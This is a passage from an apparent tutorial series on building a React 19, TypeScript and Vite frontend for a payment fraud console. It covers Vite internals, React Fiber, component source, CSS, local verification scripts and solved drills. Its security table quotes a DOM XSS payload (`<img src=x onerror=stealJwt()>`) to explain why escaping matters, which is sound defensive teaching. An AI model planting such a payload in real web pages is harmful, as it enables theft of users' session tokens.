   Vitest + JSDOM     : 5 / 5 specs PASSED (154ms execution)
   Production Build   : 22 modules transformed in 156ms (react-vendor 67.92 kB gzip)
   Live Dev Server    : ready in 313ms (GET /, /@vite/client, /src/main.tsx -> 200 OK)
   Outcome Certified  : Dev server running, blank shell live.
   Next Milestone     : Day 58 — UI Foundation (TailwindCSS + Shadcn UI layout & theme)
================================================================================
```

### What Changes Tomorrow on Day 58 (`UI Foundation: TailwindCSS + Shadcn UI`)?
Tomorrow (`Day 58`) builds directly onto today's clean TypeScript + Vite shell—WITHOUT rewriting proxy configs, Vite chunking, or `VirtualDomProbe` core logic:
1. Install TailwindCSS + utility helpers + Shadcn UI primitives (`components/ui/*`).
2. Map our `--nv-*` semantic CSS variables cleanly into Tailwind's design tokens.
3. Add a full persistent navigation rail, responsive banking sidebar, dark/contrast theme switcher, and typed placeholder route shells cleanly before **Day 59** connects live WebSockets!

---

## 17. Extended Beginner-to-Principal Compendium: How Vite, Oxc, ES Modules & Browser TCP Sockets Work Under the Hood

### 17.1 Why Traditional Bundlers Hit an $O(M)$ Startup Bottleneck vs Vite's $O(R)$ Lazy Graph

Let $M$ denote the total number of source modules in a mature enterprise banking repository (e.g., `M = 2,400` TypeScript files across 45 dashboards, settlement viewers, SHAP inspector drawers, and Airflow status panes), and let $R \subseteq M$ denote the modules reachable by the **currently opened page** (e.g., `R = 14` files for the Day 57 landing view).

- **Legacy Bundler (`Webpack` / `CRA`) Cold Start Time:**
  $$T_{\text{legacy}} = T_{\text{parse/transpile}}(M) + T_{\text{link}}(M) + T_{\text{emit\_bundle}}(M) \propto \Theta(M)$$
  As $M$ grows from `15` files to `2,400` files, cold boot degrades linearly from `1.2 s` to `30–60 s`, starving developer focus!
- **Vite Native ESM (`dev` mode) Cold Start Time:**
  $$T_{\text{vite\_dev}} = T_{\text{prebundle}}(\text{third\_party\_deps}) + T_{\text{HTTP\_serve}}(R) \approx 313\text{ ms}$$
  Notice that `react` and `react-dom` change rarely (only when you run `npm install`), so Vite caches them once inside `node_modules/.vite/deps/` via a compiled native bundler (`Rolldown` / `esbuild`). Thereafter, no matter whether NOVARIS grows from `6` `.tsx` files today (`Day 57`) to `250` `.tsx` files (`Day 64`), `npm run dev` still prints `ready in ~313 ms`!

### 17.2 Inside an HTTP Request Sequence When `vite --port 5173` Boots Live

Trace the exact TCP packets we proved live in `scripts/frontend/verify_day57_react.ps1`:
1. **`GET /` -> `HTTP 200 text/html` (`frontend/index.html`):** Vite injects `<script type="module" src="/@vite/client"></script>` cleanly so the browser opens a lightweight HMR WebSocket side-channel.
2. **`GET /@vite/client` -> `HTTP 200 application/javascript`:** Client-side Vite runtime handles CSS hot injection (`tokens.css`, `shell.css`) and React Fast Refresh module swapping cleanly without wiping React `useState` values.
3. **`GET /src/main.tsx` -> `HTTP 200 application/javascript`:** Browser fetches native ES Module. Vite compiles TSX (`<StrictMode><App /></StrictMode>`) into browser-valid JS (`jsxDEV(...)`), resolves `@/App` -> `/src/App.tsx`, and strips all TypeScript interfaces (`0` runtime bytes!).
4. **`GET /src/App.tsx` -> `HTTP 200 application/javascript`:** Browser parses imports recursively (`ShellHeader.tsx`, `BlankWorkspaceCanvas.tsx`, `VirtualDomProbe.tsx`, `ArchitectureBlueprintPane.tsx`, `environment.ts`), executes `createRoot(rootContainer).render(...)`, and paints our obsidian FinTech shell!

### 17.3 Why `manualChunks` (`react-vendor`) Cuts Production Bandwidth by `~94%` Across Deploys

Look closely at our real measured `npm run build` output:
- `react-vendor-BiUY56GW.js`: `67.92 kB` gzip (`react@19.3.1` + `react-dom@19.3.1`)
- `index-DsfWu_4G.js`: `4.58 kB` gzip (`NOVARIS` shell components)
- `index-BisFhF9h.css`: `2.72 kB` gzip (`tokens.css` + `shell.css`)

Suppose tomorrow (**Day 58**) we update button spacing or add a sidebar navigation component. Because React (`19.3.1`) did NOT change, the hash `BiUY56GW` stays **100% identical**! Every analyst browser with `Cache-Control: public, max-age=31536000, immutable` skips downloading `67.92 kB` and pulls **only the tiny ~`5 kB` updated app chunk**!

---

## 18. React 19 Fiber Architecture Deep Dive: Lanes, Hooks Linked-Lists, Commit Phases & Automatic Batching

### 18.1 What Is a React Fiber Node Under the Hood?

In simple terms, each UI element (`<ShellHeader />`, `<button>`, `<span>`) corresponds to an internal JS struct called a **Fiber** containing pointers that turn the React component tree into an interruptible linked traversal graph:
```text
FiberNode {
  tag,            // FunctionComponent | HostComponent ('div', 'span') | HostText
  type,           // VirtualDomProbe | 'span'
  key,            // e.g. 'core-shell' for list reconciliation
  stateNode,      // Pointer to actual Browser DOM Node (null for function components)
  memoizedState,  // Singly linked list of Hooks (Hook_1 -> Hook_2 -> null)
  child,          // First child Fiber
  sibling,        // Next sibling Fiber
  return,         // Parent Fiber
  alternate,      // Pointer to the previous committed Fiber ("double buffering"!)
  lanes           // 31-bit bitmask encoding update urgency (SyncLane, DefaultLane, etc.)
}
```
Notice the **`alternate` pointer ("Double Buffering" like computer graphics monitors!)**:
- React keeps **Current Tree** (what is live on screen right now) and **Work-In-Progress (WIP) Tree** (the next state being calculated in memory).
- Once the WIP render phase finishes comparing every child cleanly, React flips one single root pointer (`root.current = finishedWork`), turning WIP into Current cleanly!

### 18.2 Why Hooks (`useState`) Must Never Be Called Conditionally (`Linked List Order Rule`)

Inside [`App.tsx`](../../../frontend/src/App.tsx#L25-L26):
```tsx
const [activeView, setActiveView] = useState<ShellViewMode>('canvas'); // Hook #0
const [density, setDensity] = useState<ShellDensity>('comfortable');   // Hook #1
```
React does **NOT** track hooks by variable name (`activeView` vs `density`)—it stores them as a **positional linked list** on `fiber.memoizedState`: `[node0 ('canvas'), node1 ('comfortable')]`. If a beginner wrote `if (something) { useState(...) }`, skipping a hook mid-render shifts indices (`node1` gets read as `node0`!), corrupting state catastrophically. Always keep `useState` unconditionally at the top of components!

### 18.3 Render Phase (Pure, Interruptible) vs Commit Phase (Atomic, Synchronous)

1. **Render Phase:** React calls your TSX functions (`App()`, `VirtualDomProbe()`). Zero browser DOM mutations happen here! Because it is pure math (`UI = f(state)`), React can pause or discard obsolete renders cleanly under React 19 concurrent scheduling.
2. **Commit Phase:** Once the minimal patch list (`EffectList`) is computed, React executes all real DOM mutations (`textContent`, `setAttribute('data-density', 'compact')`) synchronously inside a single uninterrupted browser frame so operators **never** see a half-updated screen!

### 18.4 Automatic Batching in React 19 (`O(1)` Render Per Event Handler)

Suppose on Day 59 a WebSocket message handler updates three pieces of state simultaneously (`setLastTx(tx); setCount(c => c + 1); setLatencyMs(ms)`). Legacy React 17 batched updates only inside React `onClick` handlers—inside `setTimeout`, `fetch()`, or `WebSocket.onmessage`, it triggered **3 separate full re-renders**! Starting in React 18/19, `createRoot(...)` automatically batches **all** updates inside Promises, WebSockets, and timers into **1 single reconciliation pass**!

---

## 19. FinTech Frontend Security, Type Safety & Accessibility Engineering Standards (`OWASP XSS`, `WCAG`, `CSP`)

| Security / Quality Domain | Beginner Risk in Plain JS / HTML | Exact Protection Enforced in NOVARIS Day 57 |
| :--- | :--- | :--- |
| **DOM XSS Injection** | Calling `el.innerHTML = tx.merchantName` lets attacker payload `<img src=x onerror=stealJwt()>` run inside fraud analyst browser! | React TSX text interpolation (`{slot.title}`, `{probe.lastMutationKind}`) **automatically HTML-escapes text nodes**; zero `dangerouslySetInnerHTML` anywhere! |
| **Backend Secret Exposure** | Putting `AWS_SECRET_KEY` or `DB_PASSWORD` into frontend `.env` | Vite strictly blocks variables without `VITE_` prefix from entering `import.meta.env`; typed allow-list in `vite-env.d.ts` documents every permitted key cleanly. |
| **Prototype / Mutation Drift** | Mutating global app config objects (`env.gatewayBaseUrl = ...`) mid-session | `Object.freeze(...)` + `readonly` TypeScript interfaces make config & slot descriptors immutable (`Object.isFrozen(config) === true` tested!). |
| **Keyboard & Screen Reader WCAG** | Using `<div onClick={...}>` clickable cards unreachable by `Tab` key | Semantic `<button type="button">`, `role="tablist"`, `role="tab"`, `aria-selected`, `aria-label`, and crisp cyan `focus-visible` outlines! |
| **Vestibular Accessibility** | Non-stop pulsing animations triggering migraines or motion discomfort | `@media (prefers-reduced-motion: reduce)` inside `tokens.css` cleanly disables transitions & `nvPulse` animations automatically. |

---

## 20. Appendix D — Complete Verbatim Design System & Component Source Files (`tokens.css`, `shell.css`, `ShellHeader.tsx`, `BlankWorkspaceCanvas.tsx`, `VirtualDomProbe.tsx`, `ArchitectureBlueprintPane.tsx`, `index.html`, `vite-env.d.ts`, `tests/setup.ts`)

### D.1 `frontend/index.html` & `frontend/src/vite-env.d.ts`

```html
<!doctype html>
<html lang="en">
  <head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <meta
      name="description"
      content="NOVARIS Real-Time Payment Settlement Operations Console, Fraud AI Telemetry & Analyst Triage Portal (React 19 + TypeScript + Vite)"
    />
    <meta name="theme-color" content="#060b16" />
    <title>NOVARIS • Operations & Fraud Intelligence Console</title>
    <link
      rel="icon"
      type="image/svg+xml"
      href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 32 32'%3E%3Cdefs%3E%3ClinearGradient id='g' x1='0' y1='0' x2='1' y2='1'%3E%3Cstop offset='0%25' stop-color='%2300e5ff'/%3E%3Cstop offset='100%25' stop-color='%2300e676'/%3E%3C/linearGradient%3E%3C/defs%3E%3Crect width='32' height='32' rx='8' fill='%23081121'/%3E%3Cpath d='M16 4l9 4v7c0 6.1-3.9 10.9-9 13-5.1-2.1-9-6.9-9-13V8l9-4z' fill='none' stroke='url(%23g)' stroke-width='2.2'/%3E%3Cpath d='M10.5 16.5h3l2-4.5 2.5 8 2-3.5h2.5' fill='none' stroke='%2300e5ff' stroke-width='1.8' stroke-linecap='round' stroke-linejoin='round'/%3E%3C/svg%3E"
    />
  </head>
  <body>
    <div id="root"></div>
    <script type="module" src="/src/main.tsx"></script>
  </body>
</html>
```

```typescript
/// <reference types="vite/client" />

interface ImportMetaEnv {
  readonly VITE_APP_TITLE?: string;
  readonly VITE_GATEWAY_URL?: string;
  readonly VITE_FRAUD_ML_URL?: string;
  readonly VITE_WS_URL?: string;
}

interface ImportMeta {
  readonly env: ImportMetaEnv;
}
```

### D.2 `frontend/src/styles/tokens.css`

```css
:root {
  /* Core Institutional Obsidian Canvas Palette */
  --nv-bg-canvas: #050914;
  --nv-bg-surface: #0b1324;
  --nv-bg-elevated: #111c33;
  --nv-bg-glass: rgba(11, 19, 36, 0.78);

  /* Crisp Hairline Borders */
  --nv-border-subtle: rgba(148, 163, 184, 0.16);
  --nv-border-strong: rgba(56, 189, 248, 0.36);

  /* Typography Hierarchy */
  --nv-text-primary: #f1f5f9;
  --nv-text-secondary: #94a3b8;
  --nv-text-muted: #64748b;

  /* FinTech Semantic Signals */
  --nv-accent-cyan: #00e5ff;
  --nv-accent-cyan-soft: rgba(0, 229, 255, 0.12);
  --nv-accent-emerald: #00e676;
  --nv-accent-emerald-soft: rgba(0, 230, 118, 0.12);
  --nv-accent-amber: #ffb300;
  --nv-accent-amber-soft: rgba(255, 179, 0, 0.13);
  --nv-accent-violet: #7c4dff;
  --nv-accent-violet-soft: rgba(124, 77, 255, 0.14);

  /* Typography Stacks */
  --nv-font-sans: 'Inter', 'Segoe UI', -apple-system, BlinkMacSystemFont, Roboto, sans-serif;
  --nv-font-mono: 'JetBrains Mono', 'Cascadia Code', 'Fira Code', ui-monospace, monospace;

  /* Elevation & Radii */
  --nv-radius-sm: 8px;
  --nv-radius-md: 12px;
  --nv-radius-lg: 18px;
  --nv-shadow-panel: 0 20px 50px -24px rgba(0, 0, 0, 0.8), 0 0 0 1px var(--nv-border-subtle);
  --nv-shadow-glow: 0 0 36px -12px rgba(0, 229, 255, 0.32);

  --nv-space-page: clamp(1rem, 2.5vw, 2.25rem);
  --nv-transition-fast: 160ms cubic-bezier(0.22, 1, 0.36, 1);
}

*,
*::before,
*::after {
  box-sizing: border-box;
}

html,
body {
  margin: 0;
  padding: 0;
  min-height: 100%;
  background-color: var(--nv-bg-canvas);
  color: var(--nv-text-primary);
  font-family: var(--nv-font-sans);
  line-height: 1.55;
  -webkit-font-smoothing: antialiased;
  -moz-osx-font-smoothing: grayscale;
}

button {
  font: inherit;
  color: inherit;
}

code {
  font-family: var(--nv-font-mono);
}

@media (prefers-reduced-motion: reduce) {
  *,
  *::before,
  *::after {
    animation-duration: 0.01ms !important;
    animation-iteration-count: 1 !important;
    transition-duration: 0.01ms !important;
  }
}
```

### D.3 `frontend/src/components/ShellHeader.tsx`

```tsx
import type { ShellDensity, ShellEnvironmentConfig, ShellViewMode } from '@/types/shell';

interface ShellHeaderProps {
  readonly env: ShellEnvironmentConfig;
  readonly activeView: ShellViewMode;
  readonly density: ShellDensity;
  readonly onSelectView: (view: ShellViewMode) => void;
  readonly onToggleDensity: () => void;
}

const VIEW_TABS: ReadonlyArray<{ readonly id: ShellViewMode; readonly label: string }> = [
  { id: 'canvas', label: 'Blank Shell' },
  { id: 'vdom-probe', label: 'Virtual DOM Probe' },
  { id: 'blueprint', label: 'Proxy & Architecture' },
];

export function ShellHeader({
  env,
  activeView,
  density,
  onSelectView,
  onToggleDensity,
}: ShellHeaderProps) {
  return (
    <header className="nv-header" data-testid="novaris-shell-header">
      <div className="nv-header-inner">
        <div className="nv-brand">
          <div className="nv-brand-mark" aria-hidden="true">
            <svg width="22" height="22" viewBox="0 0 24 24" fill="none">
              <path
                d="M12 2.5L20 6v5.8c0 5.1-3.4 9.3-8 10.9-4.6-1.6-8-5.8-8-10.9V6l8-3.5z"
                stroke="#00E5FF"
                strokeWidth="1.9"
                strokeLinejoin="round"
              />
              <path
                d="M7.4 12.6h2.6l1.6-3.7 2.2 6.4 1.6-2.7h2.2"
                stroke="#00E676"
                strokeWidth="1.8"
                strokeLinecap="round"
                strokeLinejoin="round"
              />
            </svg>
          </div>
          <div>
            <div className="nv-brand-title-row">
              <h1 className="nv-brand-name">NOVARIS</h1>
              <span className="nv-phase-pill">{env.buildPhase}</span>
            </div>
            <p className="nv-brand-subtitle">
              Real-Time Settlement &amp; Adaptive Fraud Operations Console
            </p>
          </div>
        </div>

        <div className="nv-header-controls">
          <nav className="nv-tablist" role="tablist" aria-label="Shell workspace views">
            {VIEW_TABS.map((tab) => (
              <button
                key={tab.id}
                type="button"
                role="tab"
                className="nv-tab-btn"
                aria-selected={activeView === tab.id}
                onClick={() => onSelectView(tab.id)}
              >
                {tab.label}
              </button>
            ))}
          </nav>

          <button
            type="button"
            className="nv-density-btn"
            onClick={onToggleDensity}
            aria-label={`Switch layout density (current: ${density})`}
          >
            Density: {density}
          </button>

          <span className="nv-live-pill" data-testid="shell-live-indicator">
            <span className="nv-live-dot" aria-hidden="true" />
            SHELL LIVE • REACT {env.reactVersion}
          </span>
        </div>
      </div>
    </header>
  );
}
```

### D.4 `frontend/src/components/BlankWorkspaceCanvas.tsx` & `VirtualDomProbe.tsx` & `ArchitectureBlueprintPane.tsx`

```tsx
import { PHASE5_CAPABILITY_SLOTS } from '@/config/environment';
import type { ShellEnvironmentConfig } from '@/types/shell';

interface BlankWorkspaceCanvasProps {
  readonly env: ShellEnvironmentConfig;
}

export function BlankWorkspaceCanvas({ env }: BlankWorkspaceCanvasProps) {
  return (
    <>
      <section className="nv-hero-panel" aria-labelledby="day57-shell-heading">
        <div>
          <span className="nv-eyebrow">Day 57 Milestone • Vite Native ESM Dev Shell</span>
          <h2 id="day57-shell-heading" className="nv-hero-title">
            Blank Operations Shell Verified &amp; Ready for Phase 5 Modules
          </h2>
          <p className="nv-hero-copy">
            React 19&apos;s Virtual DOM root is mounted in strict TypeScript mode atop Vite&apos;s
            native ES module server. Zero mock financial figures are loaded here—each module card
            below marks the exact engineering day where Tailwind/Shadcn theming, live WebSocket
            streams, ECharts telemetry, TreeSHAP analyst triage, and checkout simulation attach.
          </p>
        </div>

        <div className="nv-telemetry-grid" aria-label="Frontend runtime specification">
          <div className="nv-stat-tile">
            <span className="nv-stat-label">UI Engine</span>
            <span className="nv-stat-value">React {env.reactVersion}</span>
          </div>
          <div className="nv-stat-tile">
            <span className="nv-stat-label">Type System</span>
            <span className="nv-stat-value">TypeScript Strict</span>
          </div>
          <div className="nv-stat-tile">
            <span className="nv-stat-label">Gateway Proxy</span>
            <span className="nv-stat-value">{env.gatewayBaseUrl}</span>
          </div>
          <div className="nv-stat-tile">
            <span className="nv-stat-label">Fraud-ML Proxy</span>
            <span className="nv-stat-value">{env.fraudMlBaseUrl}</span>
          </div>
        </div>
      </section>

      <section aria-labelledby="week9-slots-heading">
        <div className="nv-section-head">
          <h3 id="week9-slots-heading" className="nv-section-title">
            Week 9 Operations Shell Slots (Days 57–64 Progressive Rollout)
          </h3>
          <p className="nv-section-note">Zero mock transactions • Live data starts Day 59</p>
        </div>

        <div className="nv-slot-grid" style={{ marginTop: '0.85rem' }}>
          {PHASE5_CAPABILITY_SLOTS.map((slot) => (
            <article
              key={slot.id}
              className="nv-slot-card"
              data-status={slot.status}
              data-testid={`module-slot-${slot.id}`}
            >
              <div className="nv-slot-top">
                <span className="nv-badge" data-tone={slot.status}>
                  {slot.dayLabel}
                </span>
              </div>
              <h4 className="nv-slot-title">{slot.title}</h4>
              <span className="nv-slot-stack">{slot.stack}</span>
              <p className="nv-slot-summary">{slot.summary}</p>
            </article>
          ))}
        </div>
      </section>
    </>
  );
}
```

```tsx
import { useState } from 'react';
import type { VirtualDomProbeState } from '@/types/shell';

const INITIAL_PROBE_STATE: VirtualDomProbeState = {
  renderCycle: 1,
  lastMutationKind: 'INITIAL_MOUNT',
  mutatedAtIso: 'Booted cleanly (no state mutation yet)',
  simulatedRiskScore: 18,
};

function bandForScore(score: number): 'CLEARED' | 'REVIEW' | 'DECLINED' {
  if (score >= 70) {
    return 'DECLINED';
  }
  if (score >= 30) {
    return 'REVIEW';
  }
  return 'CLEARED';
}

export function VirtualDomProbe() {
  const [probe, setProbe] = useState<VirtualDomProbeState>(INITIAL_PROBE_STATE);

  function triggerMutation(kind: string, nextScore: number): void {
    setProbe((prev) => ({
      renderCycle: prev.renderCycle + 1,
      lastMutationKind: kind,
      mutatedAtIso: new Date().toISOString(),
      simulatedRiskScore: nextScore,
    }));
  }

  const activeBand = bandForScore(probe.simulatedRiskScore);

  return (
    <section className="nv-probe-card" aria-labelledby="vdom-probe-heading">
      <div>
        <span className="nv-eyebrow">Day 57 Concept Lab • UI = f(state)</span>
        <h2 id="vdom-probe-heading" className="nv-slot-title" style={{ fontSize: '1.25rem' }}>
          React 19 Virtual DOM Reconciliation Probe
        </h2>
        <p className="nv-hero-copy" style={{ marginTop: '0.55rem' }}>
          In imperative DOM scripting, developers manually call <code>document.getElementById</code>{' '}
          and imperatively rewrite elements, risking stale UI states. In React 19, calling{' '}
          <code>setProbe(...)</code> computes the next lightweight Virtual DOM snapshot, diffs it
          against the previous Fiber tree, and commits <strong>only</strong> the changed text nodes
          on the right while leaving the header, footer, and grid cards mounted untouched.
        </p>

        <div className="nv-probe-actions">
          <button
            type="button"
            className="nv-action-btn"
            onClick={() => triggerMutation('CLEAR_STATE_SAMPLE', 12)}
          >
            Trigger Low-Risk State (12)
          </button>
          <button
            type="button"
            className="nv-action-btn"
            onClick={() => triggerMutation('REVIEW_STATE_SAMPLE', 54)}
          >
            Trigger Triage State (54)
          </button>
          <button
            type="button"
            className="nv-action-btn"
            onClick={() => triggerMutation('DECLINE_STATE_SAMPLE', 89)}
          >
            Trigger High-Risk State (89)
          </button>
          <button
            type="button"
            className="nv-action-btn nv-action-btn--secondary"
            onClick={() => setProbe(INITIAL_PROBE_STATE)}
          >
            Reset Probe
          </button>
        </div>
      </div>

      <div className="nv-probe-log" data-testid="vdom-probe-telemetry">
        <div className="nv-probe-kv">
          <span className="nv-probe-key">reconciliation_cycle</span>
          <span className="nv-probe-val" data-testid="probe-cycle-value">
            #{probe.renderCycle}
          </span>
        </div>
        <div className="nv-probe-kv">
          <span className="nv-probe-key">last_state_action</span>
          <span className="nv-probe-val" data-testid="probe-action-value">
            {probe.lastMutationKind}
          </span>
        </div>
        <div className="nv-probe-kv">
          <span className="nv-probe-key">probe_sample_score</span>
          <span className="nv-probe-val" data-testid="probe-score-value">
            {probe.simulatedRiskScore} / 100
          </span>
        </div>
        <div className="nv-probe-kv">
          <span className="nv-probe-key">derived_policy_band</span>
          <span className="nv-probe-val" data-testid="probe-band-value">
            {activeBand}
          </span>
        </div>
        <div className="nv-probe-kv">
          <span className="nv-probe-key">last_commit_utc</span>
          <span className="nv-probe-val">{probe.mutatedAtIso}</span>
        </div>
      </div>
    </section>
  );
}
```

```tsx
import type { ShellEnvironmentConfig } from '@/types/shell';

interface ArchitectureBlueprintPaneProps {
  readonly env: ShellEnvironmentConfig;
}

export function ArchitectureBlueprintPane({ env }: ArchitectureBlueprintPaneProps) {
  return (
    <section className="nv-blueprint-box" aria-labelledby="blueprint-heading">
      <div>
        <span className="nv-eyebrow">Origin Boundary • Same-Origin Vite Proxy</span>
        <h2 id="blueprint-heading" className="nv-slot-title" style={{ fontSize: '1.2rem' }}>
          Polyglot Frontend-to-Backend Routing Topology
        </h2>
        <p className="nv-hero-copy" style={{ marginTop: '0.5rem' }}>
          By proxying <code>/api/gateway</code>, <code>/api/fraud</code>, and <code>/ws</code>{' '}
          inside Vite&apos;s dev server, the React console talks identically to relative paths in
          both local development and future Kubernetes Ingress (Phase 6)—avoiding fragile hardcoded{' '}
          <code>localhost:8080</code> URLs inside UI components.
        </p>

        <pre className="nv-code-strip">
{`Browser (:5173)
  ├── ${env.gatewayBaseUrl}/*  ──► Go 5-Layer Gateway (:8080)
  ├── ${env.fraudMlBaseUrl}/*    ──► Fraud-ML ONNX + SHAP (:8090)
  └── ${env.webSocketUrl}            ──► Full-Duplex WS Hub (Day 59)`}
        </pre>
      </div>

      <div>
        <span className="nv-eyebrow">Tooling Guarantee • Day 57 Scaffold</span>
        <h3 className="nv-slot-title" style={{ fontSize: '1.1rem' }}>
          Compile-Time &amp; Runtime Quality Gates
        </h3>
        <p className="nv-hero-copy" style={{ marginTop: '0.5rem' }}>
          Every component enters strict TypeScript verification (<code>strict: true</code>,{' '}
          <code>noUncheckedIndexedAccess</code>, <code>verbatimModuleSyntax</code>), Vite bundle
          splitting (<code>react-vendor</code>), and deterministic Vitest + Testing Library DOM
          assertions before Day 58 installs TailwindCSS and Shadcn UI primitives.
        </p>

        <pre className="nv-code-strip">
{`npm run typecheck   # tsc -b --noEmit (0 type drift)
npm run test        # Vitest JSDOM + Testing Library
npm run build       # TypeScript + Vite Rolldown bundle
npm run dev         # Native ESM HMR on 127.0.0.1:5173`}
        </pre>
      </div>
    </section>
  );
}
```

### D.5 `frontend/tests/setup.ts`

```typescript
import '@testing-library/jest-dom/vitest';
import { cleanup } from '@testing-library/react';
import { afterEach } from 'vitest';

afterEach(() => {
  cleanup();
});
```

---

## 21. Appendix E — Complete Verbatim Cross-Platform Live Verification Runners (`verify_day57_react.ps1` & `verify_day57_react.sh`)

### E.1 `scripts/frontend/verify_day57_react.ps1`

```powershell
$ErrorActionPreference = "Stop"

$RepoRoot = (Resolve-Path (Join-Path $PSScriptRoot "..\..")).Path
$FrontendDir = Join-Path $RepoRoot "frontend"
$VitePort = 15173
$BaseUrl = "http://127.0.0.1:$VitePort"

Write-Host "==================================================================" -ForegroundColor Cyan
Write-Host " NOVARIS DAY 57 VERIFICATION: React 19 + TypeScript + Vite Shell  " -ForegroundColor Cyan
Write-Host "==================================================================" -ForegroundColor Cyan

Push-Location $FrontendDir
$viteProc = $null

try {
    if (-not (Test-Path (Join-Path $FrontendDir "node_modules"))) {
        Write-Host "[0/4] Installing npm dependencies cleanly..." -ForegroundColor Yellow
        npm install
        if ($LASTEXITCODE -ne 0) { throw "npm install failed" }
    }

    Write-Host "[1/4] Running strict TypeScript check (npm run typecheck)..." -ForegroundColor Yellow
    npm run typecheck
    if ($LASTEXITCODE -ne 0) { throw "TypeScript typecheck failed" }

    Write-Host "[2/4] Running Vitest + Testing Library DOM specs (npm run test)..." -ForegroundColor Yellow
    npm run test
    if ($LASTEXITCODE -ne 0) { throw "Vitest suite failed" }

    Write-Host "[3/4] Building production Vite bundle (npm run build)..." -ForegroundColor Yellow
    npm run build
    if ($LASTEXITCODE -ne 0) { throw "Vite production build failed" }
    if (-not (Test-Path (Join-Path $FrontendDir "dist\index.html"))) {
        throw "Expected dist/index.html after Vite build"
    }

    Write-Host "[4/4] Booting live Vite dev server on $BaseUrl and probing ESM delivery..." -ForegroundColor Yellow
    $viteBin = Join-Path $FrontendDir "node_modules\vite\bin\vite.js"
    $viteProc = Start-Process -FilePath "node" `
        -ArgumentList "`"$viteBin`" --host 127.0.0.1 --port $VitePort --strictPort" `
        -WorkingDirectory $FrontendDir `
        -PassThru `
        -NoNewWindow

    $ready = $false
    for ($i = 0; $i -lt 40; $i++) {
        Start-Sleep -Milliseconds 250
        try {
            $resp = Invoke-WebRequest -Uri "$BaseUrl/" -UseBasicParsing -TimeoutSec 2
            if ($resp.StatusCode -eq 200) {
                $ready = $true
                break
            }
        } catch {
            # Wait for Vite socket bind
        }
    }
    if (-not $ready) { throw "Vite dev server failed to respond on $BaseUrl within 10s" }

    $htmlResp = Invoke-WebRequest -Uri "$BaseUrl/" -UseBasicParsing
    if ($htmlResp.Content -notmatch '<div id="root"></div>') {
        throw "index.html missing <div id='root'></div>"
    }
    if ($htmlResp.Content -notmatch '/src/main\.tsx') {
        throw "index.html missing /src/main.tsx ESM entrypoint"
    }

    $clientResp = Invoke-WebRequest -Uri "$BaseUrl/@vite/client" -UseBasicParsing
    if ($clientResp.StatusCode -ne 200) {
        throw "/@vite/client HMR module failed with status $($clientResp.StatusCode)"
    }

    $mainTsxResp = Invoke-WebRequest -Uri "$BaseUrl/src/main.tsx" -UseBasicParsing
    if ($mainTsxResp.StatusCode -ne 200 -or $mainTsxResp.Content -notmatch 'createRoot') {
        throw "/src/main.tsx did not compile cleanly via Vite ESM"
    }

    $appTsxResp = Invoke-WebRequest -Uri "$BaseUrl/src/App.tsx" -UseBasicParsing
    if ($appTsxResp.StatusCode -ne 200 -or $appTsxResp.Content -notmatch 'BlankWorkspaceCanvas') {
        throw "/src/App.tsx did not serve expected compiled component tree"
    }

    Write-Host "  -> GET /                  : HTTP 200 (<div id='root'></div> verified)" -ForegroundColor Green
    Write-Host "  -> GET /@vite/client      : HTTP 200 (HMR client active)" -ForegroundColor Green
    Write-Host "  -> GET /src/main.tsx      : HTTP 200 (React 19 createRoot compiled)" -ForegroundColor Green
    Write-Host "  -> GET /src/App.tsx       : HTTP 200 (Blank shell JSX compiled)" -ForegroundColor Green
    Write-Host "DAY_57_REACT_VITE_SHELL_VERIFIED" -ForegroundColor Green
}
finally {
    if ($null -ne $viteProc -and -not $viteProc.HasExited) {
        Stop-Process -Id $viteProc.Id -Force -ErrorAction SilentlyContinue
    }
    Pop-Location
}
```

### E.2 `scripts/frontend/verify_day57_react.sh`

```bash
#!/usr/bin/env bash
set -euo pipefail

REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
FRONTEND_DIR="${REPO_ROOT}/frontend"
VITE_PORT=15173
BASE_URL="http://127.0.0.1:${VITE_PORT}"
VITE_PID=""

cleanup() {
  if [[ -n "${VITE_PID}" ]] && kill -0 "${VITE_PID}" 2>/dev/null; then
    kill "${VITE_PID}" 2>/dev/null || true
    wait "${VITE_PID}" 2>/dev/null || true
  fi
}
trap cleanup EXIT

cd "${FRONTEND_DIR}"

if [[ ! -d "node_modules" ]]; then
  npm install
fi

npm run typecheck
npm run test
npm run build
test -f "${FRONTEND_DIR}/dist/index.html"

node "${FRONTEND_DIR}/node_modules/vite/bin/vite.js" --host 127.0.0.1 --port "${VITE_PORT}" --strictPort >/tmp/novaris_day57_vite.log 2>&1 &
VITE_PID=$!

for _ in $(seq 1 40); do
  if curl -fsS "${BASE_URL}/" >/dev/null 2>&1; then
    break
  fi
  sleep 0.25
done

curl -fsS "${BASE_URL}/" | grep -q '<div id="root"></div>'
curl -fsS "${BASE_URL}/@vite/client" >/dev/null
curl -fsS "${BASE_URL}/src/main.tsx" | grep -q 'createRoot'
curl -fsS "${BASE_URL}/src/App.tsx" | grep -q 'BlankWorkspaceCanvas'

echo "DAY_57_REACT_VITE_SHELL_VERIFIED"
```

---

## 22. Worked Mastery Self-Assessment & Frontend Systems Drills (`10` Solved Problems)

1. **Drill 1 — Exact vs Heuristic Diff Complexity:** Compare exact tree edit distance $n^3$ vs React Fiber heuristic $n$ for `n = 800` DOM nodes.  
   *Solution:* Exact $= 800^3 = 5.12 \times 10^8$ comparisons vs Fiber $\approx 800$ comparisons — a **$640,000\times$ asymptotic reduction**!
2. **Drill 2 — Vendor Cache Efficiency:** Given `dist/assets/react-vendor-BiUY56GW.js` (`67.92 kB` gzip) and `dist/assets/index-DsfWu_4G.js` (`4.58 kB` gzip), what fraction of JS payload stays cached on Day 58 when React isn't upgraded?  
   *Solution:* $67.92 / (67.92 + 4.58) = 67.92 / 72.50 = \mathbf{93.68\%}$ stays in browser cache!
3. **Drill 3 — Strict Null Guard:** Write the runtime guard if `document.getElementById('root')` returns `null`.  
   *Solution:* `if (!rootContainer) throw new Error(...)` narrows `HTMLElement | null` -> `HTMLElement` cleanly!
4. **Drill 4 — Calibrated Band Function Purity:** Compute `bandForScore(29)`, `bandForScore(30)`, `bandForScore(69)`, `bandForScore(70)`.  
   *Solution:* `CLEARED`, `REVIEW`, `REVIEW`, `DECLINED` — matching NOVARIS's Phase 4 `[0,30) / [30,70) / [70,100]` policy identically!
